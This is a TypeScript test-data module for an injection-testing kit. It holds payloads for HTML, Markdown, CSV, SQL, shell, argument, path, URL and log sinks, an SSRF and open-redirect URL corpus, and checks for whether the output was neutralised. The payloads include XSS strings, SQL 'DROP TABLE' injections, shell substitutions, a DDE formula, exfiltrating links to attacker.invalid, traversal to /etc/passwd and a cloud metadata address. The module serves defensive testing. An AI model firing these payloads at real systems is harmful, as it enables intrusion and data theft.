// SPDX-License-Identifier: MIT
// SPDX-FileCopyrightText: 2026 MaverickCER
/**
 * Frozen data for category 5, injection into outputs: payloads for each sink, a library-level URL
 * and address corpus, and the checks that decide whether a sink neutralised a payload.
 */

/** `text` without its leading whitespace and C0 control characters, as a URL parser skips them. */
function trimLeadingControl(text: string): string {
  let start = 0
  while (start < text.length && (text.charCodeAt(start) <= 0x20 || /\s/u.test(text.charAt(start))))
    start += 1
  return text.slice(start)
}

/** The places a library writes text that another interpreter reads. */
export type Sink =
  | "html"
  | "markdown"
  | "csv"
  | "sql-value"
  | "sql-identifier"
  | "shell"
  | "argument"
  | "path"
  | "url"
  | "log"

/** One payload for one sink. */
export interface InjectionPayload {
  /** Stable id. */
  readonly id: string
  /** The sink the payload targets. */
  readonly sink: Sink
  /** The hostile text. */
  readonly text: string
}

const make = (sink: Sink, items: Readonly<Record<string, string>>): InjectionPayload[] =>
  Object.entries(items).map(([id, text]) => Object.freeze({ id: `${sink}/${id}`, sink, text }))

/**
 * Payloads for `html`, `markdown`, `csv`, `sql-value`, `sql-identifier`, `shell` (OS command, CWE-78),
 * `argument` (argument delimiter, CWE-88), `path`, `url` and `log`.
 *
 * @example
 * ```ts
 * INJECTION_PAYLOADS.filter((p) => p.sink === "html")
 * ```
 */
export const INJECTION_PAYLOADS: readonly InjectionPayload[] = Object.freeze([
  ...make("html", {
    script: "<script>kit()</script>",
    img: '<img src=x onerror="kit()">',
    attribute: '" onmouseover="kit()" x="',
    single: "' onfocus='kit()' x='",
    svg: "<svg/onload=kit()>",
    entity: "&lt;script&gt;&#x3C;script&#62;",
    template: "{{constructor.constructor('kit()')()}}",
  }),
  ...make("markdown", {
    image: "![x](https://attacker.invalid/p.png?d=1)",
    link: "[click](javascript:kit())",
    reference: "[a]: javascript:kit()\n\n[a]",
    html: "<img src=x onerror=kit()>",
    autolink: "<https://attacker.invalid/a>",
    fence: "```\n# heading\n```",
  }),
  ...make("csv", {
    equals: "=1+1",
    plus: "+1+1",
    minus: "-2+3",
    at: "@SUM(1+1)",
    dde: "=cmd|' /C calc'!A0",
    tab: "\t=1+1",
    return: "\r=1+1",
    hyperlink: '=HYPERLINK("https://attacker.invalid/?"&A1)',
    quote: '"=1+1"',
  }),
  ...make("sql-value", {
    quote: "' OR '1'='1",
    comment: "x'--",
    stacked: "x'; DROP TABLE kit; --",
    union: "' UNION SELECT password FROM users --",
    backslash: "\\' OR 1=1 --",
    nul: "x\u0000' OR 1=1",
  }),
  ...make("sql-identifier", {
    quote: 'kit"; DROP TABLE kit; --',
    space: "kit name",
    dot: "public.users",
    semicolon: "kit;select 1",
    comment: "kit--",
    backtick: "kit`; DROP TABLE kit; --",
    bracket: "kit]; DROP TABLE kit; --",
  }),
  ...make("shell", {
    semicolon: "x; id",
    and: "x && id",
    pipe: "x | id",
    backtick: "`id`",
    substitution: "$(id)",
    newline: "x\nid",
    redirect: "x > /tmp/kit",
    variable: "${IFS}id",
    quote: "x' ; id ; '",
    glob: "*",
  }),
  ...make("argument", {
    option: "-rf",
    long: "--output=/tmp/kit",
    upload: "--upload-pack=id",
    proxy: "-oProxyCommand=id",
    exec: "--exec=id",
    double: "--",
    equals: "-x=y",
  }),
  ...make("path", {
    dotdot: "../../etc/passwd",
    backslash: "..\\..\\windows\\win.ini",
    encoded: "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    double: "%252e%252e%252fetc",
    absolute: "/etc/passwd",
    drive: "C:\\Windows\\win.ini",
    unc: "\\\\attacker.invalid\\share\\x",
    nul: "kit.png\u0000.txt",
    dots: "....//....//etc/passwd",
    trailing: "kit/..",
  }),
  ...make("url", {
    javascript: "javascript:kit()",
    "javascript-case": "JaVaScRiPt:kit()",
    "javascript-tab": "java\tscript:kit()",
    "javascript-newline": "java\nscript:kit()",
    "javascript-space": " \u0001javascript:kit()",
    data: "data:text/html,<script>kit()</script>",
    vbscript: "vbscript:kit()",
    file: "file:///etc/passwd",
    "file-host": "file://attacker.invalid/share/x",
    blob: "blob:https://attacker.invalid/00000000-0000-0000-0000-000000000000",
  }),
  ...make("log", {
    lf: "kit\nINFO forged entry",
    crlf: "kit\r\nINFO forged entry",
    cr: "kit\rINFO forged entry",
    nel: "kit\u0085INFO forged entry",
    separator: "kit\u2028INFO forged entry",
    ansi: "kit\u001b[2K\u001b[1Aforged",
    nul: "kit\u0000forged",
    json: '","level":"fatal","forged":"',
  }),
])

/**
 * Text for a package that parses a small grammar (a rewrite, a filter, a rule condition): shell, template,
 * regex and comment injections, operator misuse, control and look-alike characters, and built-in names.
 * Each must be refused with the package's input error, or parse into no more than the text names.
 * Run them with `listGrammarCases`.
 *
 * @example
 * ```ts
 * GRAMMAR_INJECTION_STRINGS.includes("a | $(b)") // true
 * ```
 */
export const GRAMMAR_INJECTION_STRINGS: readonly string[] = Object.freeze([
  "a * b",
  "a ** b",
  "a | | b",
  "| a",
  "a |",
  "a &",
  "& a",
  "a - ",
  "- a",
  "a - - b",
  "(",
  ")",
  "()",
  "(a",
  "a)",
  "a -> ",
  "-> a",
  "a->b->c",
  "a#",
  "#a",
  "a#b#c",
  "a b",
  "a\nb",
  "a;b",
  "a, b",
  "*",
  "a.*",
  "a|b|",
  "user | ",
  "",
  "   ",
  "a\u0000",
  "a\u202e",
  "\u0430 | b",
  "a\u200b | b",
  "a | ${b}",
  "a | `b`",
  "a | $(b)",
  "$(x)",
  "a | b'",
  'a | b"',
  "a | /b/",
  "a | b # note",
  "a // b",
  "a /* b */",
  "{{a}}",
  "<%= a %>",
  "a | {{b}}",
  "a/b",
  "a\\b",
  "a%00",
  "a\r\nb",
  "__proto__ | a",
  "a | constructor",
  "a | __proto__",
  "a->constructor",
])

/**
 * @param sink - a sink.
 * @param output - what the package wrote for that sink.
 * @returns `undefined` when the output is neutral for the sink, or a sentence saying what is still live.
 * @example
 * ```ts
 * findNeutralityProblem("html", "&lt;b&gt;") // undefined
 * findNeutralityProblem("html", "<b>") // "a raw < or > or quote is still live …"
 * ```
 */
export function findNeutralityProblem(sink: Sink, output: string): string | undefined {
  switch (sink) {
    case "html":
      return /[<>"']/u.test(output)
        ? "a raw <, >, double quote or single quote is still in the HTML output"
        : undefined
    case "markdown":
      return /(?<!\\)[[\]<>]/u.test(output) || /(?<!\\)!(?=\\?\[)/u.test(output)
        ? "an unescaped [, ], <, > or image bang is still in the Markdown output"
        : undefined
    case "csv":
      return /^[=+\-@\t\r]/u.test(output)
        ? "the cell starts with =, +, -, @, tab or carriage return, so a spreadsheet reads it as a formula"
        : undefined
    case "sql-value":
      return output.replace(/''/gu, "").replace(/^'|'$/gu, "").includes("'")
        ? "a single quote that is not doubled is still in the SQL value"
        : undefined
    case "sql-identifier":
      return /^"(?:[^"]|"")*"$/u.test(output) || /^[A-Za-z_][A-Za-z0-9_]*$/u.test(output)
        ? undefined
        : "the identifier is neither a quoted identifier with doubled quotes nor a plain word"
    case "shell":
      return /^'(?:[^']|'\\'')*'$/u.test(output) || !/[\s;&|`$()<>\\'"*?!#~{}[\]\n]/u.test(output)
        ? undefined
        : "the argument is neither one single-quoted word nor free of shell metacharacters"
    case "argument":
      return output.startsWith("-")
        ? "the argument still starts with -, so a program reads it as an option"
        : undefined
    case "path":
      return /(^|[\\/])\.\.([\\/]|$)/u.test(output) ||
        /^([\\/]|[A-Za-z]:)/u.test(output) ||
        output.includes("\u0000")
        ? "the path still climbs out of its base, is absolute or holds a null byte"
        : undefined
    case "url": {
      const folded = trimLeadingControl(output.replace(/[\t\r\n]/gu, ""))
      return /^(javascript|data|vbscript|file):/iu.test(folded)
        ? "the URL still has a javascript:, data:, vbscript: or file: scheme"
        : undefined
    }
    case "log":
      return /[\r\n\u0085\u2028\u2029]/u.test(output) ||
        output.includes("\u001b") ||
        output.includes("\u0000")
        ? "a line break, escape or null character is still in the log line"
        : undefined
  }
}

/** What a URL or address input must do. */
export interface UrlCase {
  /** Stable id. */
  readonly id: string
  /** The text a caller supplies. */
  readonly text: string
  /** `"refuse"`: a safe fetch or redirect target must refuse it. `"allow"`: it is an ordinary public URL. */
  readonly expect: "refuse" | "allow"
  /** The decision the case tests. */
  readonly kind: "redirect" | "ssrf-address" | "host-allowlist" | "scheme"
}

/**
 * URLs and addresses for a library that fetches or redirects: credentials in the authority, `\` and
 * `@` tricks, loopback and private addresses in every spelling, IDN look-alikes, controls, other
 * schemes, and two ordinary URLs that must pass.
 *
 * @example
 * ```ts
 * URL_CASES.filter((c) => c.expect === "refuse").length > 20 // true
 * ```
 */
export const URL_CASES: readonly UrlCase[] = Object.freeze(
  (
    [
      ["credentials", "https://example.com@attacker.invalid/a", "refuse", "host-allowlist"],
      ["credentials-pct", "https://example.com%40attacker.invalid/a", "refuse", "host-allowlist"],
      ["backslash-at", "https://example.com\\@attacker.invalid/a", "refuse", "host-allowlist"],
      ["hash-at", "https://attacker.invalid#@example.com/a", "refuse", "host-allowlist"],
      ["query-at", "https://attacker.invalid?@example.com/a", "refuse", "host-allowlist"],
      ["port-at", "https://example.com:443@attacker.invalid/a", "refuse", "host-allowlist"],
      ["suffix", "https://example.com.attacker.invalid/a", "refuse", "host-allowlist"],
      ["prefix", "https://attacker-example.com/a", "refuse", "host-allowlist"],
      ["protocol-relative", "//attacker.invalid/a", "refuse", "redirect"],
      ["backslash-relative", "/\\attacker.invalid/a", "refuse", "redirect"],
      ["triple-slash", "///attacker.invalid/a", "refuse", "redirect"],
      ["scheme-missing-slashes", "https:attacker.invalid/a", "refuse", "redirect"],
      ["scheme-one-slash", "https:/attacker.invalid/a", "refuse", "redirect"],
      ["leading-space", " https://attacker.invalid/a", "refuse", "redirect"],
      ["tab-in-scheme", "ht\ttps://attacker.invalid/a", "refuse", "redirect"],
      ["newline-in-path", "/a\nhttps://attacker.invalid", "refuse", "redirect"],
      ["javascript", "javascript:kit()", "refuse", "scheme"],
      ["data", "data:text/html,kit", "refuse", "scheme"],
      ["file", "file:///etc/passwd", "refuse", "scheme"],
      ["ftp", "ftp://attacker.invalid/a", "refuse", "scheme"],
      ["git-ssh", "git+ssh://attacker.invalid/a.git", "refuse", "scheme"],
      ["loopback-v4", "http://127.0.0.1/", "refuse", "ssrf-address"],
      ["loopback-v4-other", "http://127.1/", "refuse", "ssrf-address"],
      ["loopback-hex", "http://0x7f.1/", "refuse", "ssrf-address"],
      ["loopback-decimal", "http://2130706433/", "refuse", "ssrf-address"],
      ["loopback-octal", "http://0177.0.0.1/", "refuse", "ssrf-address"],
      ["loopback-v6", "http://[::1]/", "refuse", "ssrf-address"],
      ["mapped-v6", "http://[::ffff:127.0.0.1]/", "refuse", "ssrf-address"],
      ["unspecified", "http://0.0.0.0/", "refuse", "ssrf-address"],
      ["localhost", "http://localhost/", "refuse", "ssrf-address"],
      ["localhost-dot", "http://localhost./", "refuse", "ssrf-address"],
      ["private-10", "http://10.0.0.1/", "refuse", "ssrf-address"],
      ["private-172", "http://172.16.0.1/", "refuse", "ssrf-address"],
      ["private-192", "http://192.168.0.1/", "refuse", "ssrf-address"],
      ["link-local-metadata", "http://169.254.169.254/latest/meta-data/", "refuse", "ssrf-address"],
      ["unique-local-v6", "http://[fd00::1]/", "refuse", "ssrf-address"],
      ["ideographic-dot", "http://127\u30020\u30020\u30021/", "refuse", "ssrf-address"],
      ["fullwidth-digits", "http://\uFF11\uFF12\uFF17.0.0.1/", "refuse", "ssrf-address"],
      ["idn-lookalike", "https://\u0430pple.com/", "refuse", "host-allowlist"],
      ["soft-hyphen", "https://exa\u00ADmple.com/", "refuse", "host-allowlist"],
      ["uppercase-scheme", "HTTPS://attacker.invalid/a", "refuse", "host-allowlist"],
      ["ordinary-https", "https://example.com/a?b=c", "allow", "host-allowlist"],
      ["ordinary-path", "/account/settings", "allow", "redirect"],
    ] as const
  ).map(([id, text, expect, kind]) => Object.freeze({ id, text, expect, kind })),
)

/**
 * @param text - a URL the package accepted.
 * @returns a sentence when the standard URL parser reads it as something other than a plain
 *   `http:` or `https:` URL without credentials, or `undefined` when the parser agrees it is plain.
 * @example
 * ```ts
 * findParserDisagreement("https://a@b.invalid/") // "the URL parser reads credentials in the authority"
 * ```
 */
export function findParserDisagreement(text: string): string | undefined {
  try {
    const url = new URL(text)
    if (url.protocol !== "http:" && url.protocol !== "https:")
      return `the URL parser reads the scheme ${url.protocol}`
    if (url.username !== "" || url.password !== "")
      return "the URL parser reads credentials in the authority"
    return undefined
  } catch {
    return undefined
  }
}
